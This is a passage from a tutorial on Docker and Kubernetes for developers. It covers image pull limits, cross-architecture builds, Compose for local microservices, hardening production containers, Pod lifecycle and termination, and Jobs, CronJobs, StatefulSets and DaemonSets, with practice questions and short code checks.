> **Never deploy `:latest` (or any mutable tag like `:main`) to production.** If a node restarts and pulls `:latest`, half your fleet can silently end up running v2 while the other half runs v1, and `kubectl rollout undo` cannot even roll back reliably.

#### Pull limits, mirrors, and images that disappear

A registry is an external dependency of every deploy and of every node that starts. Plan for its limits:

1. **Docker Hub limits pulls**: 100 per 6 hours for each IP address without login, 200 per 6 hours for a logged-in free account, unlimited for paid plans. All your nodes and CI jobs behind one NAT gateway share *one* IP address.
2. **A multi-architecture pull counts per architecture.** Checking whether a tag has changed does not count.
3. **Use a pull-through cache**: Amazon ECR, Google Artifact Registry and Harbor can stand in front of Docker Hub. The first pull goes to Docker Hub, all others are served from your own registry.
4. **Copy what you depend on**: public images get moved, renamed, or put behind a paid plan. For base images and Helm charts that production needs, keep a copy under your own name.
5. **Clean up with care**: a retention rule that deletes "untagged images older than 30 days" also deletes the image a Deployment uses by digest. Exclude everything that is running.

### Questions

1. A Mac-built image crashes with `exec format error`. Why?

You built an image on your M3 MacBook (`docker build -t acme/api:1.0 .`), pushed it to ECR, and deployed it to an x86_64 EKS cluster. The Pod immediately enters `CrashLoopBackOff` with `exec /app/server: exec format error`. Why?

#### 1. Build for the Target Platform **ARM64 binary on x86_64**

`docker build` defaulted to your host's architecture (`linux/arm64`). When the x86_64 Linux kernel tried to execute an ARM64 ELF binary, it rejected it with `ENOEXEC` (`exec format error`). Fix it by building with `docker buildx build --platform linux/amd64,linux/arm64 --push` (and preferably building all production images in CI, not on developer laptops). The exit code of this failure is `255`, because the container could not even start its program.

```javascript
// A policy check for CI: every image in a manifest must be pinned by a complete digest
const isPinned = (ref) => /@sha256:[0-9a-f]{64}$/.test(ref);

const digest = "7d3e9f8c1b2a4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6";
console.log(isPinned("ghcr.io/acme/api:latest"));                     // false
console.log(isPinned(`ghcr.io/acme/api:1.4.2@sha256:${digest}`));     // true
console.log(isPinned("ghcr.io/acme/api:1.4.2@sha256:7d3e9f8c"));      // false
```

```python
def is_pinned(image_ref):
    return "@sha256:" in image_ref

print(is_pinned("ghcr.io/acme/api:latest"))                    # False
print(is_pinned("ghcr.io/acme/api:1.4.2@sha256:7d3e9f8c"))     # True
```

2. Only new nodes hit the image pull rate limit. Explain and fix

Monday 09:00: the cluster autoscaler adds twelve nodes. On all of them, Pods hang in `ImagePullBackOff` with `429 Too Many Requests – toomanyrequests: You have reached your unauthenticated pull rate limit`. The Pods on old nodes run fine. Explain why only the new nodes fail, how you end the incident, and how you make it impossible.

#### 1. Authenticate the Image Pulls **One shared IP, no login**

1. **Why only the new nodes**: old nodes have the image on disk and do not need the registry. New nodes must download everything, including the DaemonSet images, all at the same time and from one shared IP address. One hundred pulls are used up quickly.
2. **End the incident**: give the nodes a login. An `imagePullSecret` with a paid or at least a free account changes the limit immediately, because it counts per account and not per address. If you have the image in your own registry, point the Deployment there.
3. **Make it impossible**: production images never come from Docker Hub directly but through your own registry or a pull-through cache. This also protects you when Docker Hub is down.
4. **How to notice earlier**: the registry sends the remaining number in a response header; check it in CI.

```bash
TOKEN=$(curl -s "https://auth.docker.io/token?service=registry.docker.io&scope=repository:ratelimitpreview/test:pull" | jq -r .token)
curl -s --head -H "Authorization: Bearer $TOKEN" https://registry-1.docker.io/v2/ratelimitpreview/test/manifests/latest \
  | grep -i ratelimit
# ratelimit-limit: 100;w=21600          (100 pulls in a window of 21600 s = 6 h)
# ratelimit-remaining: 76;w=21600
```

> **Interactive animation:** `q-19-pull-rate-limit`

<a id="20-local-microservices"></a>

## 20. Local Microservices with Compose

### Theory

- **Service DNS** `http://payments:8001` <!-- great -->
- **Optional services** `profiles: [debug, workers]` <!-- good -->
- **Fast dev loop** `docker compose watch` <!-- great -->

Running one container locally is easy; running four collaborating microservices plus Postgres, Redis, and a queue without melting your laptop requires three Compose features most developers overlook:

1. **User-defined networks & internal DNS**: Services on the same network resolve each other by service name (`orders` calls `http://payments:8001`) while keeping internal ports *unpublished* from the host (`expose` instead of `ports`) so you avoid host port collisions.
2. **Compose Profiles (`profiles`)**: Mark heavy optional services (e.g., Jaeger, Grafana, seeders) with `profiles: ["observability"]` so `docker compose up` stays fast by default, and `docker compose --profile observability up` turns them on only when needed.
3. **Compose Watch (`develop.watch`)**: Syncs code edits directly into a running container or triggers targeted rebuilds automatically when a dependency file such as `requirements.txt` changes — far cleaner than brittle host bind mounts.

> **Diagram:** `compose-watch` — Compose Watch: Code Is Copied In, New Dependencies Force a Rebuild. Save a file in `orders/src` → `sync` copies it into the running container. Save `requirements.txt` → `rebuild` → new container. `jaeger` starts only with its profile.

> **Analogy** 🏙️
>
> **Picture it — a miniature city on your desk**
>
> Every microservice has its own street address on a private road network, optional power plants (profiles) only switch on when you flip their breaker, and healthchecks ensure the bank opens before the shops start sending customers there.

> **Interactive animation:** `service-topology` — rendered by the page script in the HTML version.

```yaml
services:
  gateway:
    build: ./gateway
    ports:
      - "8080:8080"
    environment:
      ORDERS_URL: http://orders:8000
    depends_on:
      orders:
        condition: service_healthy

  orders:
    build: ./orders
    expose: ["8000"]            # Internal-only: reachable by gateway, not host
    healthcheck:
      # Slim images have no curl: use the runtime that is already in the image
      test: ["CMD", "python", "-c", "import urllib.request as u; u.urlopen('http://127.0.0.1:8000/healthz', timeout=2)"]
      interval: 5s
      retries: 5
      start_period: 10s
    develop:
      watch:
        - action: sync
          path: ./orders/src
          target: /app/src
        - action: rebuild
          path: ./orders/requirements.txt

  jaeger:
    image: jaegertracing/jaeger:2.23.0     # version 2; the old "all-in-one" 1.x images are end of life
    profiles: ["observability"]
    ports:
      - "16686:16686"                      # web UI
      - "4318:4318"                        # OTLP over HTTP: where your services send traces
```

```bash
# Start core services with live code sync
docker compose watch
#  Container dev-orders-1   Healthy
#  Container dev-gateway-1  Started
# Watch enabled

# Opt in to tracing UI when debugging a slow call
docker compose --profile observability up -d jaeger
#  Container dev-jaeger-1   Started
```

#### When to Use It & How to Approach Problems with It

1. **A service call gets `ECONNREFUSED`?** Use the service name. `localhost` means the calling container.
2. **The stack is too heavy for your laptop?** Put optional services behind `profiles`.
3. **A healthy service turns unhealthy on a slim image?** Read the health check log. The tool it calls may be missing.
4. **Editing code all day?** Use `docker compose watch`. For ports and volumes, see [topic 7](#7-ports-volumes-compose).

- **Strength — realistic multi-service integration locally** You catch serialization, timeout, and network bugs on your laptop instead of waiting for staging.
- **Weakness — RAM ceiling on laptops** Running 15 services locally does not scale; once a company grows past ~5–8 services, point local services at a shared dev cluster (using tools like Telepresence or Mirrord) instead of running the whole company on one MacBook.

> **Warning**
>
> **Never hardcode `localhost:8000` for service-to-service URLs.** Inside container A, `localhost` is container A — not container B. Always inject service URLs via environment variables (`ORDERS_URL=http://orders:8000`).

### Questions

1. `gateway` gets `ECONNREFUSED` calling `orders` in Compose. Why?

In a Compose stack with `gateway` and `orders`, `gateway` fails with `ECONNREFUSED 127.0.0.1:8000`, even though `orders` exposes port `8000`. Why?

#### 1. Call Services by Name **`localhost` is the caller**

`gateway` is calling `localhost:8000` (`127.0.0.1`), which loops back to `gateway`'s own network namespace. Because each container gets its own network namespace, `gateway` must call `http://orders:8000` using Compose's embedded DNS server.

```javascript
// Fail at start-up with a clear message instead of failing later with ECONNREFUSED
const requireUrl = (env, name) => {
  const url = new URL(env[name] ?? (() => { throw new Error(`${name} is not set`); })());
  if (env.IN_CONTAINER === "1" && ["localhost", "127.0.0.1"].includes(url.hostname))
    throw new Error(`${name} points to this container itself: ${url.origin}`);
  return url.origin;
};

console.log(requireUrl({ ORDERS_URL: "http://orders:8000" }, "ORDERS_URL"));   // http://orders:8000
try {
  requireUrl({ ORDERS_URL: "http://localhost:8000", IN_CONTAINER: "1" }, "ORDERS_URL");
} catch (e) {
  console.log(e.message);   // ORDERS_URL points to this container itself: http://localhost:8000
}
```

```python
import os

orders_url = os.environ.get("ORDERS_URL", "http://orders:8000")
print("Calling:", orders_url)   # Calling: http://orders:8000
```

> **Interactive animation:** `q-20-localhost-call`

2. A slim image turns a working service unhealthy. Find out why

You move a service from `python:3.14` to `python:3.14-slim`. `docker compose up` now ends with `dependency failed to start: container shop-orders-1 is unhealthy`. But the service answers when you call it from the host. Its healthcheck is `curl -f http://localhost:8000/health`. What is wrong, and how do you find it in one command?

#### 1. Read the Health Check Log **`curl` is missing**

1. **The app is fine, the check is broken.** A healthcheck runs *inside* the container. The slim image contains no `curl`, so the check itself cannot start, and Docker counts that as a failure.
2. **One command shows it**: Docker keeps the output of the last five checks in `.State.Health.Log`.
3. **Fix**: use a tool that is in the image (`python`, `node`, `wget` in Alpine, `pg_isready` in Postgres), or give your program a small `healthcheck` subcommand. Do not install `curl` only for this.
4. **Two more traps**: use `127.0.0.1` instead of `localhost`, because `localhost` can resolve to the IPv6 address `::1` where the server does not listen. And remember that a Docker `HEALTHCHECK` is ignored by Kubernetes, which uses the probes from [topic 11](#11-probes-resources).

```bash
docker inspect shop-orders-1 --format '{{json .State.Health.Log}}' | jq -r '.[-1].Output'
# OCI runtime exec failed: exec failed: unable to start container process: exec: "curl": executable file not found in $PATH
```

<a id="21-production-containers"></a>

## 21. Hardening Production Containers

### Theory

- **User** `runAsNonRoot: true` <!-- great -->
- **Filesystem** `readOnlyRootFilesystem: true` <!-- great -->
- **Capabilities** `drop: [ALL]` <!-- great -->
- **Base image** `distroless / hardened / slim` <!-- great -->

A default container runs as `root` (UID 0), has a writable root filesystem, holds 14 Linux capabilities (single root powers such as `CAP_NET_RAW` or `CAP_CHOWN`), and ships a shell (`sh`/`bash`) plus package managers. If an attacker finds an RCE vulnerability in your web framework, those defaults turn a minor bug into full compromise.

Hardening a production container takes five concrete rules that cost almost zero developer effort:

1. **Minimal or distroless base image**: Use `gcr.io/distroless/*` or pinned `-slim`/`-alpine` images with no shell or package manager.
2. **Non-root user**: Set `USER 10001` in the Dockerfile *and* enforce `runAsNonRoot: true` in Kubernetes `securityContext`.
3. **Read-only root filesystem**: Set `readOnlyRootFilesystem: true` and mount an explicit `emptyDir` at `/tmp` for any temporary files your app writes.
4. **Drop all Linux capabilities**: Set `capabilities: { drop: ["ALL"] }` and `allowPrivilegeEscalation: false`.
5. **Default seccomp profile**: Enable `seccompProfile: { type: RuntimeDefault }` to block about 44 rarely needed system calls (`mount`, `reboot`, `kexec_load`). Docker does this by default; Kubernetes does not unless you ask for it.

> **Diagram:** `hardening-blocks` — An Attacker Gets Code Execution: Each Rule Removes One Next Step. RCE bug → no shell or tools (slim/distroless) → not root (UID 10001) → cannot change program files (only `/tmp`) → no capabilities → `mount` and `reboot` blocked by seccomp.

> **Analogy** 🏦
>
> **Picture it — a bank teller behind reinforced glass**
>
> The teller (your app process) only gets the exact drawer of cash they need (`/tmp` writable), cannot unlock the vault (`drop: ALL`), cannot remodel the lobby (`readOnlyRootFilesystem`), and has no spare keys (`runAsNonRoot`).

```yaml
# Hardened Kubernetes Pod securityContext — safe default for almost every app
spec:
  securityContext:
    runAsNonRoot: true
    runAsUser: 10001
    fsGroup: 10001
    seccompProfile:
      type: RuntimeDefault
  containers:
    - name: api
      image: ghcr.io/acme/api@sha256:7d3e9f8c...
      securityContext:
        allowPrivilegeEscalation: false
        readOnlyRootFilesystem: true
        capabilities:
          drop: ["ALL"]
      volumeMounts:
        - name: tmp
          mountPath: /tmp
  volumes:
    - name: tmp
      emptyDir:
        sizeLimit: 100Mi
```

```bash
# Verify a container image has no critical CVEs and runs non-root
trivy image --severity HIGH,CRITICAL --exit-code 1 ghcr.io/acme/api:1.4.2
# ghcr.io/acme/api:1.4.2 (debian 12.8)
# Total: 0 (HIGH: 0, CRITICAL: 0)
```

#### When to Use It & How to Approach Problems with It

1. **Before any image goes to production:** non-root, read-only root filesystem, all capabilities dropped, small base image.
2. **The app crashes writing to `/tmp`?** Mount an `emptyDir` there. Do not switch read-only off.
3. **`runAsNonRoot` blocks the Pod?** Set a numeric `USER`. A user name cannot be verified.
4. **Many teams share the cluster?** Enforce the rules for the whole namespace, not one manifest at a time.

- **Strength — massive blast-radius reduction** Even if an attacker achieves code execution inside your app, they cannot change your program or the system files, find no tools to work with, and cannot become root. (They can still write to `/tmp`; it is the reason to keep that volume small.)
- **Weakness — apps that write to local directories break until configured** Legacy libraries that write caches to `/app/.cache` or `/var/tmp` will throw `EROFS: read-only file system` until you point `TMPDIR` or mount an `emptyDir`.

> **Warning**
>
> **Never use `privileged: true` in an application Pod.** A privileged container disables seccomp, grants every Linux capability, and exposes host devices — it is effectively root on the host node.

#### Enforce it for the whole namespace

A rule that depends on every author remembering it will be forgotten. Kubernetes has a built-in check, **Pod Security Admission**, that needs only labels on the namespace. There are three profiles: `privileged` (no limits), `baseline` (blocks the known dangerous settings), and `restricted` (demands non-root, dropped capabilities, no privilege escalation, and a seccomp profile).

1. **Start with `warn` and `audit`**: nothing is blocked, but `kubectl apply` prints what would fail.
2. **Fix the workloads**, then switch on `enforce`.
3. **Know the blind spot**: `enforce` looks at *Pods*. `kubectl apply` of a bad Deployment succeeds, but no Pod appears. The reason is in the events of the ReplicaSet.

```yaml
apiVersion: v1
kind: Namespace
metadata:
  name: prod
  labels:
    pod-security.kubernetes.io/enforce: baseline
    pod-security.kubernetes.io/warn: restricted
    pod-security.kubernetes.io/audit: restricted
```

> **Interactive animation:** `pod-security-rollout` — rendered by the page script in the HTML version.

### Questions

1. A read-only root filesystem crashes on `/tmp`. Should you revert?

You enabled `readOnlyRootFilesystem: true` on your Python FastAPI Pod and it now crashes with `OSError: [Errno 30] Read-only file system: '/tmp/tmp8a3f'`. Should you revert `readOnlyRootFilesystem`?

#### 1. Mount a Scratch Volume **Keep it read-only**

No. Keep `readOnlyRootFilesystem: true` so the container binary and OS directories remain immutable, and mount a size-limited `emptyDir` volume at `/tmp` (with `sizeLimit: 100Mi`). That gives temporary scratch space to Python/libraries while still preventing attackers from modifying `/app` or `/usr/bin` and capping disk usage.

```javascript
const rules = {
  "runs as non-root": (s) => s.runAsNonRoot === true,
  "read-only root file system": (s) => s.readOnlyRootFilesystem === true,
  "no privilege escalation": (s) => s.allowPrivilegeEscalation === false,
  "all capabilities dropped": (s) => s.capabilities?.drop?.includes("ALL") === true,
  "default seccomp profile": (s) => s.seccompProfile?.type === "RuntimeDefault",
};
const audit = (s) => Object.keys(rules).filter((name) => !rules[name](s));

console.log(audit({ runAsNonRoot: true, readOnlyRootFilesystem: true }));
// [ 'no privilege escalation', 'all capabilities dropped', 'default seccomp profile' ]
```

```python
sec = {
    "runAsNonRoot": True,
    "readOnlyRootFilesystem": True,
    "allowPrivilegeEscalation": False,
    "drop_all_caps": True,
}
failed = [k for k, v in sec.items() if (k == "allowPrivilegeEscalation" and v) or (k != "allowPrivilegeEscalation" and not v)]
print("Hardening failures:", failed)   # Hardening failures: []
```

2. `runAsNonRoot` blocks a `USER node` image. Why, and how to fix it?

You add `runAsNonRoot: true` to a Deployment whose Dockerfile ends with `USER node`. The image does not run as root, yet the new Pod is stuck in `CreateContainerConfigError`. Why, and what is the smallest correct fix?

#### 1. Declare a Numeric User ID **Name cannot be verified**

1. **What the kubelet checks**: before it starts the container, it must prove that the user is not UID 0. It reads the user from the image configuration and finds the *name* `node`.
2. **Why it cannot prove it**: to translate a name into a number it would have to open `/etc/passwd` inside the image. It does not do that, because the file is controlled by the image, and a name like `node` could be mapped to 0. So it refuses.
3. **Smallest fix**: use a number. Either `USER 1000` in the Dockerfile (the `node` user of the official image has UID 1000) or `runAsUser: 1000` in the Pod's `securityContext`.
4. **Check the files too**: with a new UID the app may not be able to read files that were copied as root with tight permissions. `COPY --chown=1000:1000` solves it.

```bash
kubectl describe pod web | tail -1
#   Warning  Failed  10s  kubelet  Error: container has runAsNonRoot and image has non-numeric user (node),
#                                  cannot verify user is non-root (pod: "web_prod(4c3195b3-…)", container: api)
docker run --rm node:26-alpine id node
# uid=1000(node) gid=1000(node) groups=1000(node),1000(node)
```

> **Interactive animation:** `q-21-numeric-user`

<a id="unit-6"></a>

## Unit 6 — Kubernetes in Depth for Developers

How the control plane schedules and terminates your Pods, which workload controller to choose beyond Deployments, how packets and DNS actually flow, how to survive node drains and cascading failures, and how to autoscale and package manifests cleanly.

<a id="22-k8s-architecture"></a>

## 22. Kubernetes Control Plane & Pod Lifecycle

### Theory

- **Brain** `API Server + etcd` <!-- great -->
- **Node agent** `kubelet + containerd` <!-- good -->
- **Termination** `preStop → SIGTERM → SIGKILL` <!-- great -->

In [topic 9](#9-k8s-reconcile) you saw the reconciliation loop from the outside. Inside a cluster, five components execute every `kubectl apply`:

1. **API Server (`kube-apiserver`)**: The single front door — authenticates, authorizes (RBAC), runs admission webhooks, validates schemas, and reads/writes `etcd`. No other component talks to `etcd` directly.
2. **`etcd`**: Distributed Raft key-value store holding all desired and reported cluster state.
3. **Controller Manager**: Runs the built-in loops (Deployment, ReplicaSet, EndpointSlice, Job, Node).
4. **Scheduler (`kube-scheduler`)**: Watches unscheduled Pods (`nodeName == ""`), filters nodes that satisfy requests/taints/affinity, scores them, and binds each Pod to a node.
5. **`kubelet` (on each worker node)**: Watches Pods bound to its node, calls the container runtime (`containerd`) to pull images and start containers, runs probes, and reports Pod status back.

#### Zero-downtime Pod termination sequence

When a Pod is deleted during a rolling update, two things happen **in parallel**: `kube-proxy`/Ingress controllers remove the Pod's IP from load balancers, *and* `kubelet` sends `SIGTERM` to your container. Because it can take a few seconds until every node and load balancer has removed the address, your app may still receive *new* requests after `SIGTERM` has arrived. A short `preStop` pause (for example 5 seconds) delays the `SIGTERM`: the Pod keeps serving normally while the address disappears everywhere.

> **Diagram:** `termination-race` — Pod deletion starts two paths at the same time. Path A: EndpointSlice → every node → load balancer, done after about 3 s. Path B: kubelet → preStop sleep 5 s → SIGTERM → drain → exit 0. Because of the 5 s pause, path A is finished before the app stops accepting.

> **Analogy** 🚦
>
> **Picture it — closing a tollbooth lane**
>
> You turn the overhead lane light red (`Endpoints` removal) and wait five seconds (`preStop`) for cars already in the lane to pass through before dropping the barrier (`SIGTERM`).

> **Interactive animation:** `pod-lifecycle` — rendered by the page script in the HTML version.

```yaml
spec:
  terminationGracePeriodSeconds: 35
  containers:
    - name: api
      image: ghcr.io/acme/api@sha256:7d3e9f8c...
      lifecycle:
        preStop:
          sleep:
            seconds: 5        # built in, works in images without a shell (stable since 1.34)
```

```bash
# Watch exact Pod phase transitions during a rollout
kubectl get pods -l app=api -w
# NAME                  READY   STATUS              RESTARTS   AGE
# api-7f8b9c-abc12      0/1     Pending             0          0s
# api-7f8b9c-abc12      0/1     ContainerCreating   0          1s
# api-7f8b9c-abc12      0/1     Running             0          3s
# api-7f8b9c-abc12      1/1     Running             0          6s
# api-5d4a1b-xyz99      1/1     Terminating         0          3d
```

#### When to Use It & How to Approach Problems with It

1. **Deploys drop requests?** Add a short `preStop` pause and handle `SIGTERM`. See [topic 8](#8-docker-debugging).
2. **A Pod hangs in Terminating?** Follow the order: `preStop`, `SIGTERM`, grace period, `SIGKILL`.
3. **Control plane down?** Ask which component does each job. Running Pods keep serving, but no new changes happen.
4. **A helper must run beside or before the app?** Use a native sidecar for the first case and an init container for the second.

- **Strength — decoupled, fault-tolerant architecture** Because every component only watches the API server, the scheduler or controller manager can restart without killing a single running Pod.
- **Weakness — eventual consistency during termination** Without `preStop` + graceful `SIGTERM` handling, rolling updates under high traffic cause a small number of `502`/`ECONNRESET` errors on every deploy.

> **Interview**
>
> **What interviewers probe:** "Why do we still see occasional 502 errors during rolling updates even though we set `maxUnavailable: 0` and handle `SIGTERM`?" Because `EndpointSlice` propagation to `kube-proxy` and the Ingress controller is asynchronous and races against `kubelet` sending `SIGTERM`. A 5-second `preStop` hook (while the Pod still serves in-flight requests) closes the race window.

#### Init containers and native sidecars

A Pod can hold more than one container. Which kind you choose decides *when* it starts and stops:

1. **Init containers** run one after another *before* the app starts, and each must finish successfully. Use them to wait for something or to prepare files. They run again for every new Pod.
2. **Native sidecars** are init containers with `restartPolicy: Always` (stable since Kubernetes 1.33). They start before the app, keep running beside it, and are stopped *after* it. Use them for proxies, log shippers, and secret agents.
3. **Extra normal containers** start together with the app in no guaranteed order. This was the old way to write a sidecar. It has two well-known problems: the app starts before the proxy is ready, and a Job never finishes because the helper never ends.

```yaml
spec:
  initContainers:
    - name: wait-for-config            # runs once, must finish
      image: busybox:1.37
      command: ["sh", "-c", "until nslookup config-service; do sleep 1; done"]
    - name: proxy                      # native sidecar: starts second, lives as long as the app
      image: envoyproxy/envoy:v1.39.6
      restartPolicy: Always
      startupProbe:
        tcpSocket: { port: 15001 }     # the app starts only after this succeeds
  containers:
    - name: api
      image: ghcr.io/acme/api@sha256:7d3e9f8c...
```

### Questions

1. Walk through why a Pod hangs in Terminating and exits with 137

A Pod is stuck in `Terminating` for 30 seconds on every deploy and then exits with code 137. Walk through the timeline of what happened.

#### 1. Follow the Shutdown Timeline **SIGKILL after 30 s**

At `t=0s`, Kubernetes sets `deletionTimestamp` and sends `SIGTERM` to PID 1. Either PID 1 is `/bin/sh` (shell-form `CMD`) which ignores `SIGTERM`, or the application didn't register a `SIGTERM` handler (or hung waiting for an idle DB connection). At `t=30s` (`terminationGracePeriodSeconds`), `kubelet` gives up and sends `SIGKILL`, resulting in exit code `137`.

```javascript
// Everything between "delete" and SIGKILL must fit into terminationGracePeriodSeconds
const check = ({ preStop, longestRequest, closePools, grace }) => {
  const needed = preStop + longestRequest + closePools;
  return `${needed}s of ${grace}s -> ${needed < grace ? "safe" : "requests will be cut off"}`;
};
console.log(check({ preStop: 5, longestRequest: 18, closePools: 2, grace: 35 }));   // 25s of 35s -> safe
console.log(check({ preStop: 5, longestRequest: 60, closePools: 2, grace: 30 }));   // 67s of 30s -> requests will be cut off
```

```python
pre_stop_sec = 5
drain_sec = 20
grace_period_sec = 35
safe = (pre_stop_sec + drain_sec) < grace_period_sec
print(f"Budget: {pre_stop_sec + drain_sec}s / {grace_period_sec}s -> safe={safe}")
# Budget: 25s / 35s -> safe=True
```

> **Interactive animation:** `q-22-sigkill-137`

2. The control plane is down for ten minutes. What still works?

The whole control plane of your cluster is unreachable for ten minutes: API server, scheduler, controller manager, `etcd`. What happens to the traffic of your users? Name three things that keep working and three that do not.

#### 1. Ask Who Does the Work **Traffic keeps flowing**

1. **Users notice nothing at first.** The control plane is not in the path of a request. Traffic flows through the load balancer, the rules on each node, and your Pods.
2. **Keeps working**: running containers; the forwarding rules that are already on the nodes; restarts of a crashed container, because the *kubelet* on the node does this itself, and also its probes.
3. **Does not work**: deploys, `kubectl`, and new Pods; autoscaling; replacing the Pods of a node that fails *now*; new endpoints and removal of unready Pods from Services, because the EndpointSlices are not updated.
4. **So the danger grows with time**: everything that would need a *change* is frozen. A second failure during these ten minutes is not repaired.
5. **Consequence for design**: an application must not call the Kubernetes API in its request path, for example to look up configuration or to check a leader for each request.

```javascript
const needsApiServer = {
  "restart a crashed container on its node": false,   // kubelet
  "route a request to an existing Pod": false,        // rules in the node's kernel
  "remove a Pod that is not ready from a Service": true,
  "start a replacement for a dead node's Pods": true,
  "scale from 3 to 6 replicas": true,
};
const frozen = Object.entries(needsApiServer).filter(([, v]) => v).map(([k]) => k);
console.log(frozen.length, "of", Object.keys(needsApiServer).length, "are frozen");   // 3 of 5 are frozen
```

<a id="23-k8s-workloads"></a>

## 23. Beyond Deployments: Jobs, CronJobs, StatefulSets & DaemonSets

### Theory

- **Deployment** `stateless web/worker` <!-- great -->
- **Job / CronJob** `run-to-completion tasks` <!-- great -->
- **StatefulSet** `stable identity + per-pod disk` <!-- good -->
- **DaemonSet** `one pod per node` <!-- ok -->

Deployments assume every replica is identical and interchangeable. Four other built-in controllers handle workloads that do not fit that mold:

1. **Job**: Runs one or more Pods until a target number succeed (`completions`), retrying failures up to `backoffLimit`. Ideal for database migrations, backfills, or batch exports.
2. **CronJob**: Creates a `Job` on a cron schedule (`0 2 * * *`). Set `concurrencyPolicy: Forbid` if overlapping runs would corrupt data, and set `timeZone`, because the default is the time zone of the controller (usually UTC).
3. **StatefulSet**: Gives each Pod a stable ordinal hostname (`kafka-0`, `kafka-1`, `kafka-2`), ordered startup/teardown, and its own dedicated `PersistentVolumeClaim` (`volumeClaimTemplates`). Used for databases, queues, and consensus clusters.
4. **DaemonSet**: Runs exactly one Pod on every matching node — used by platform teams for log shippers (Fluent Bit), metrics agents (Node Exporter), and CNI plugins.

> **Diagram:** `four-controllers` — Four Controllers for Pods That Are Not Interchangeable. Job: fail → retry → done. CronJob: `0 2 * * *` → a new Job each night. StatefulSet: `kafka-0..2`, each with its own disk. DaemonSet: one log agent on every node.

> **Analogy** 🧰
>
> **Picture it — hiring staff for different roles**
>
> **Deployments** are interchangeable cashiers; **Jobs** are a moving crew hired to finish one task and leave; **CronJobs** are the nightly cleaning crew; **StatefulSets** are assigned-desk specialists who keep their own filing cabinet; **DaemonSets** are one security guard posted on every floor.

> **Interactive animation:** `statefulset-identity` — rendered by the page script in the HTML version.

```yaml
# CronJob for nightly report generation — safe concurrency & history limits
apiVersion: batch/v1
kind: CronJob
metadata:
  name: nightly-billing-summary
spec:
  schedule: "0 2 * * *"
  timeZone: "Europe/Berlin"
  concurrencyPolicy: Forbid
  startingDeadlineSeconds: 3600      # still start if the controller was down for up to an hour
  successfulJobsHistoryLimit: 3
  failedJobsHistoryLimit: 3
  jobTemplate:
    spec:
      backoffLimit: 2                # retry a failed run twice
      activeDeadlineSeconds: 600     # stop after 10 minutes, including retries
      ttlSecondsAfterFinished: 86400 # delete the finished Job and its Pods after a day
      template:
        spec:
          restartPolicy: OnFailure
          containers:
            - name: billing
              image: ghcr.io/acme/billing@sha256:7d3e9f8c...
              command: ["python", "-m", "billing.nightly"]
```

```bash
# Trigger a CronJob manually right now for testing
kubectl create job --from=cronjob/nightly-billing-summary manual-test-1
# job.batch/manual-test-1 created

kubectl logs job/manual-test-1
# Processed 1,420 invoices in 8.4s
```

#### When to Use It & How to Approach Problems with It

1. **Does the work finish?** Use a Job, or a CronJob for a schedule. Set `concurrencyPolicy: Forbid` if runs must not overlap.
2. **Needs a stable name and its own disk?** Use a StatefulSet. **One Pod per node?** Use a DaemonSet.
3. **A schema migration?** Run one Job per release, not an init container in every replica.
4. **A Job never completes?** Check for a sidecar that never exits and make it a native sidecar.

- **Strength — the right lifecycle semantics out of the box** Jobs stop when done instead of crash-looping; StatefulSets preserve per-node identity across restarts.
- **Weakness — StatefulSets are not a free managed database** Running Postgres in a StatefulSet still leaves you owning backups, point-in-time recovery, failover, and upgrades. For most product teams, managed databases (RDS, Cloud SQL) beat self-hosting in Kubernetes.

> **Warning**
>
> **Always make `Job` and `CronJob` code idempotent.** Because Kubernetes guarantees *at-least-once* execution (a node can die right after your Job commits work but before reporting success), re-running the same Job must not double-charge a customer.

### Questions

1. Why not run a schema migration as an `initContainer`?

Why shouldn't you run a database schema migration as an `initContainer` on a 10-replica `Deployment`?

#### 1. Run One Job per Release **10 replicas would race**

Several Pods start at the same time and run the `initContainer` in parallel, causing lock contention or race conditions on the migration table. Worse, every later scale-up, eviction or node replacement runs the migration script again, at a moment nobody chose. Run migrations once per release as a dedicated **Kubernetes Job** (e.g., a Helm `pre-upgrade` hook or Argo CD `PreSync` hook) before the Deployment rolls out.

```python
def pick_controller(stateless, runs_to_completion, scheduled, per_node):
    if per_node:
        return "DaemonSet"
    if runs_to_completion:
        return "CronJob" if scheduled else "Job"
    return "Deployment" if stateless else "StatefulSet"

print(pick_controller(True, False, False, False))   # Deployment
print(pick_controller(True, True, True, False))     # CronJob
print(pick_controller(False, False, False, False))  # StatefulSet
```

2. A nightly Job never completes after adding a log shipper. Fix it

A nightly Job processes invoices in four minutes. Last week you added a second container that ships logs. Since then the Job never completes: `kubectl get pods` shows `1/2 NotReady`, and because of `concurrencyPolicy: Forbid` no new run has started for six days. What happened, and what is the modern fix?

#### 1. Use a Native Sidecar **Shipper never exits**

1. **When a Job is finished**: when *all* normal containers of the Pod have ended. The invoice container ended after four minutes; the log shipper runs forever by design.
2. **Why nothing alerted**: nothing failed. The Job is "active". `Forbid` then did exactly what it says and skipped every following night.
3. **Fix**: move the shipper to `initContainers` with `restartPolicy: Always`. Kubernetes stops such a sidecar when the main container is done, and the Job completes.
4. **Safety net**: `activeDeadlineSeconds` would have ended the hanging Job on the first night. Always set it.
5. **Alert on absence**: for scheduled work, alert when the *last success* is too old (`kube_cronjob_status_last_successful_time`), not only on failures.

```bash
kubectl get jobs,pods
# NAME                  STATUS     COMPLETIONS   DURATION   AGE
# job.batch/old-style   Running    0/1           101s       101s
# job.batch/sidecar     Complete   1/1           38s        101s
#
# NAME                  READY   STATUS      RESTARTS   AGE
# pod/old-style-4wh5v   1/2     NotReady    0          101s
# pod/sidecar-tnb9m     0/2     Completed   0          101s
```

```yaml
spec:
  template:
    spec:
      restartPolicy: Never
      initContainers:
        - name: log-shipper
          image: fluent/fluent-bit:5.2.2
          restartPolicy: Always          # this line makes it a sidecar
      containers:
        - name: billing
          image: ghcr.io/acme/billing@sha256:7d3e9f8c...
```

> **Interactive animation:** `q-23-job-sidecar`

<a id="24-k8s-networking-deep"></a>

## 24. Kubernetes Networking, CoreDNS, kube-proxy & NetworkPolicies

### Theory

- **Pod network** `flat L3, every Pod has its own IP` <!-- great -->
- **DNS** `<svc>.<ns>.svc.cluster.local` <!-- great -->
- **Default security** `all pods can talk to all pods` <!-- bad -->

In [topic 12](#12-k8s-config-networking) you wired a `Service` and `Ingress`. Under the hood, Kubernetes enforces a flat networking model: every Pod gets a unique cluster-routable IP (assigned by the CNI plugin like Cilium or Calico) and can reach any other Pod IP without NAT.

